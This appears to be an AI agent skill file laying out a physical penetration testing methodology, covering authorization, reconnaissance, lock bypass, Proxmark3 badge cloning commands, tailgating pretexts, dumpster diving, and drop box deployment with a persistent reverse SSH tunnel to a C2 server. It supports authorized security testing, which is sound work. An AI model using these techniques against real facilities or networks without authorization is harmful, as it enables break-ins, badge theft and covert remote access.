---
name: physical-testing-methodology
description: Physical security assessment methodology, facility reconnaissance, lock assessment (picking, bypass), badge cloning, tailgating tests, dumpster diving, drop box deployment, physical security reporting. Use when performing physical penetration testing.
---

# Physical Testing Methodology

## Purpose

Provide a comprehensive methodology for conducting physical security penetration tests against facilities and physical access controls. Covers reconnaissance, lock bypass, badge cloning, tailgating, dumpster diving, and covert device deployment. Ensures tests are conducted safely, legally, and with proper documentation for defensible reporting.

## Prerequisites

- Written authorization letter (carry on person at all times during testing)
- Emergency contact numbers for client security and legal teams
- Facility addresses and floor plans (if provided)
- Lock picking toolset (tension wrenches, picks, rakes, bypass tools)
- Proxmark3 or similar RFID/NFC reader-writer
- Covert recording capability (body camera or hidden camera, legally authorized)
- Drop box hardware (Raspberry Pi, LAN Turtle, or similar)
- Appropriate clothing for various pretexts (delivery, maintenance, business attire)
- Get-out-of-jail letter signed by authorized client representative

## Core Workflow

### Phase 1 - Engagement Planning and Legal Preparation

1. Obtain written authorization specifying exact facilities, floors, and rooms in scope
2. Confirm local laws regarding lock picking tools, recording, and trespass
3. Establish communication protocols with client point of contact
4. Define success criteria (access server room, retrieve document, plant device)
5. Plan testing windows and coordinate with client for safety

```
# Authorization document must include:
# - Specific facility addresses
# - Date and time windows for testing
# - Areas explicitly in scope and out of scope
# - Permitted techniques (lock picking, badge cloning, tailgating)
# - Emergency contact names and phone numbers
# - Statement authorizing possession of lock picking tools on premises
# - Client representative signature and date
#
# Carry copies:
# - Physical copy in wallet/pocket
# - Digital copy on phone
# - Copy provided to local law enforcement liaison (if applicable)
```

### Phase 2 - External Reconnaissance

1. Conduct drive-by and walk-by surveillance of target facilities
2. Document entry/exit points, security cameras, and guard positions
3. Observe employee patterns (arrival times, smoking areas, lunch routines)
4. Identify delivery areas, loading docks, and service entrances
5. Photograph or sketch facility exterior and perimeter security

```bash
# External reconnaissance documentation:
# - Google Maps/Earth satellite imagery analysis
# - Street View for initial facility assessment
# - Note camera positions, types (PTZ vs fixed), and blind spots
# - Identify access control types on each entrance (keypad, badge, key, open)
# - Document guard rotation schedules and patrol patterns
# - Note vehicle gate mechanisms and visitor parking procedures

# Photography tips:
# - Use phone camera casually (avoid appearing to surveil)
# - Capture badge reader models (HID, AMAG, Lenel)
# - Note lock manufacturers visible on doors
# - Document lighting conditions for night operations
# - Identify dumpster locations and collection schedules

# OSINT for physical security:
# - Check building permits for floor plans (public records)
# - Review job postings for security technology mentioned
# - Search social media for employee posts with facility photos
# - Check vendor websites for case studies mentioning target
```

### Phase 3 - Lock Assessment and Bypass

1. Identify lock types on target entry points during reconnaissance
2. Prepare appropriate bypass tools for identified lock types
3. Attempt lock picking, bumping, or bypass under cover
4. Document time-to-open and technique used for each lock

```bash
# Common lock bypass techniques:
#
# Pin tumbler locks (Schlage, Kwikset):
# - Single pin picking (SPP): tension wrench + hook pick
# - Raking: tension wrench + snake/bogota rake
# - Bump key: appropriate blank + bump hammer
# - Estimated time: 30 seconds to 5 minutes
#
# Wafer locks (filing cabinets, some interior doors):
# - Jiggler keys or wafer picks
# - Often very fast bypass: 5-30 seconds
#
# Tubular locks (kiosks, vending machines, some server racks):
# - Tubular lock pick (7 or 8 pin)
# - Estimated time: 30 seconds to 2 minutes
#
# Electronic locks with keypads:
# - Check for default codes (1234, 0000, manufacturer defaults)
# - UV light or thermal camera to identify frequently pressed buttons
# - Shoulder surfing during reconnaissance
#
# Panic bar / crash bar doors:
# - Under-door tool (UDT) to pull handle from outside
# - Air gap manipulation with wire or shim
# - Latch slipping with travelers hook or shove knife
#
# Magnetic locks:
# - Check for request-to-exit (REX) sensor exploitation
# - Motion sensor triggering from outside (slide paper under door)
# - Power failure behavior (fail-safe = opens, fail-secure = stays locked)
```

### Phase 4 - Badge and Access Control Testing

1. Identify badge technology in use (125kHz, 13.56MHz, smart card)
2. Attempt to read and clone employee badges
3. Test badge readers for known vulnerabilities
4. Attempt replay attacks against access control systems

```bash
# Proxmark3 badge cloning workflow:

# Identify card technology
proxmark3> lf search
proxmark3> hf search

# For HID 125kHz Prox cards:
proxmark3> lf hid read
# Output: HID Prox TAG ID: 2006XXXXXX (XXXX) - Format Len: 26bit
proxmark3> lf hid clone -r 2006XXXXXX

# For HID iCLASS:
proxmark3> hf iclass reader
proxmark3> hf iclass dump
# Requires additional steps for iCLASS SE/SEOS

# For MIFARE Classic:
proxmark3> hf mf autopwn
# Attempts known key attacks and nested attack
# Clone to magic MIFARE card if successful

# For MIFARE DESFire (more difficult):
# Generally resistant to cloning
# Focus on relay/replay attacks instead

# Badge reader bypass:
# - Test if reader accepts expired/revoked cards
# - Check for card format validation (facility code only vs full card number)
# - Test magnetic stripe fallback on dual-technology readers

# Long-range badge reading:
# - Extended antenna on Proxmark3 for covert reads
# - Position near badge-heavy areas (elevators, entrances)
# - Read range: 1-3 feet with long-range antenna
```

### Phase 5 - Tailgating and Social Engineering Entry

1. Select entry points with highest traffic for tailgating attempts
2. Dress appropriately for chosen pretext (delivery, maintenance, new employee)
3. Attempt entry during peak traffic times (morning arrival, lunch return)
4. Document challenge rate and responses to tailgating attempts

```
# Tailgating techniques:
#
# The Hands-Full approach:
# - Carry boxes, coffee cups, or equipment
# - Approach door as employee badges in
# - Most people hold the door for someone with full hands
#
# The Phone Call:
# - Be engaged in a phone conversation while approaching
# - Appear distracted and follow through held door
# - Reduces likelihood of being questioned
#
# The Smoker's Return:
# - Join employees in designated smoking area
# - Follow group back inside after break
# - Natural blending with returning group
#
# The Delivery Pretext:
# - Wear delivery uniform or carry branded packages
# - Approach loading dock or front desk
# - "I have a delivery for [name from OSINT], which floor?"
#
# The IT/Maintenance Pretext:
# - Carry toolbag and wear appropriate attire
# - Claim work order for network closet/HVAC/plumbing
# - Refer to specific (real) building systems identified in recon
#
# Challenge response preparation:
# - "I'm new, my badge hasn't been activated yet"
# - "I left my badge at my desk, running back from lunch"
# - "IT sent me to check the [specific system]"
# - Reference real employee names from OSINT
```

### Phase 6 - Dumpster Diving and Document Recovery

1. Identify dumpster and recycling bin locations during reconnaissance
2. Schedule collection times to access before pickup
3. Search for sensitive documents, media, and discarded equipment
4. Document all findings with photographs

```
# Dumpster diving targets:
# - Printed documents (reports, emails, org charts, network diagrams)
# - Sticky notes with passwords or access codes
# - Old hard drives and storage media
# - Discarded badges or access cards
# - Shredded documents (cross-cut less recoverable than strip-cut)
# - Old equipment labels with IP addresses or hostnames
# - Visitor logs and sign-in sheets
#
# Safety precautions:
# - Wear heavy gloves (puncture resistant)
# - Use a flashlight for nighttime operations
# - Avoid biological waste containers
# - Work in pairs for safety
# - Have cover story ready if confronted
#
# Legal considerations:
# - Dumpsters on public property are generally fair game
# - Dumpsters on private property require authorization
# - Locked/fenced dumpster areas need explicit permission
# - Confirm with client legal team before proceeding
```

### Phase 7 - Drop Box and Covert Device Deployment

1. Prepare drop box devices configured for remote access
2. Identify optimal deployment locations (network closets, under desks)
3. Deploy devices during authorized facility access
4. Verify remote connectivity and document deployment

```bash
# Raspberry Pi drop box configuration:
# Pre-configure before deployment

# Set up reverse SSH tunnel (persistent)
# /etc/systemd/system/reverse-tunnel.service
# [Service]
# ExecStart=/usr/bin/autossh -M 0 -N -o "ServerAliveInterval=30" \
#   -o "ServerAliveCountMax=3" -R 2222:localhost:22 user@c2server
# Restart=always

# Configure network interfaces for DHCP
# /etc/network/interfaces
# auto eth0
# iface eth0 inet dhcp

# Add cellular modem for out-of-band access (optional)
# Configure wvdial or NetworkManager for 4G/LTE modem

# LAN Turtle deployment:
# - Plug inline between target device and network port
# - Transparent bridge mode for stealth
# - Configure reverse shell or SSH tunnel module
# - Powered by USB from target device

# WiFi Pineapple deployment:
# - Position for maximum WiFi coverage of target area
# - Configure evil twin of corporate SSID
# - Enable PineAP for client probing
# - Power via battery pack or hidden outlet

# Documentation for each device:
# - Serial number or identifier
# - Deployment location (room, position, photo)
# - Deployment time
# - Network configuration
# - Remote access verification status
# - Planned retrieval date
```

### Phase 8 - Evidence Collection and Reporting

1. Compile all evidence chronologically with timestamps
2. Map findings to physical security control failures
3. Calculate success rates for each attack vector
4. Provide prioritized remediation recommendations

```
# Physical security report structure:
#
# 1. Executive Summary
#    - Overall physical security posture rating
#    - Key findings summary (what access was gained)
#    - Critical risk areas identified
#
# 2. Methodology
#    - Testing dates and times
#    - Techniques attempted and results
#    - Tools and equipment used
#
# 3. Detailed Findings (per attack vector)
#    - Lock Bypass: which locks defeated, time required, technique
#    - Badge Cloning: card technology, cloning success, access gained
#    - Tailgating: entry points tested, success rate, challenge rate
#    - Dumpster Diving: sensitive materials recovered
#    - Device Deployment: devices planted, network access achieved
#
# 4. Photographic Evidence
#    - Timestamped photos of each phase
#    - Access control weaknesses documented visually
#    - Sensitive areas accessed
#
# 5. Recommendations (prioritized)
#    - Critical: immediate action items
#    - High: address within 30 days
#    - Medium: address within 90 days
#    - Low: consider for future improvements
#
# 6. Device Retrieval Confirmation
#    - All deployed devices retrieved and accounted for
#    - Network impact assessment (none expected)
```

## Quick Reference

| Item | Detail |
|------|--------|
| Authorization | Carry signed letter at ALL times during testing |
| Lock Picks | Standard set + bypass tools appropriate to target locks |
| Badge Cloning | Proxmark3 with long-range antenna and blank cards |
| Recording | Body camera or hidden camera (legally authorized) |
| Drop Boxes | Raspberry Pi, LAN Turtle, WiFi Pineapple |
| Communication | Encrypted channel with client POC (Signal, encrypted radio) |
| Tailgating Times | Peak: 8-9 AM, 12-1 PM (lunch return), 5-6 PM |
| Dumpster Timing | Night before scheduled pickup for maximum material |
| Emergency | Client POC phone number memorized and on speed dial |
| Evidence Format | Timestamped photos, video, and detailed written log |

## Constraints

- Always carry the signed authorization letter during any on-site testing
- Never pick locks on doors marked as fire exits or emergency egress
- Never disable or tamper with fire safety systems, alarms, or life safety equipment
- Never use force to gain entry; all physical bypass must be non-destructive unless explicitly authorized
- Never leave deployed devices untracked; maintain exact inventory with planned retrieval dates
- Immediately cease and contact client POC if confronted by law enforcement
- Never access areas explicitly marked as out of scope in the authorization document
- Comply with all local laws regarding lock pick tool possession and recording consent
- Never photograph or document individuals who are not relevant to the engagement
- Retrieve all deployed devices before engagement conclusion and confirm with client
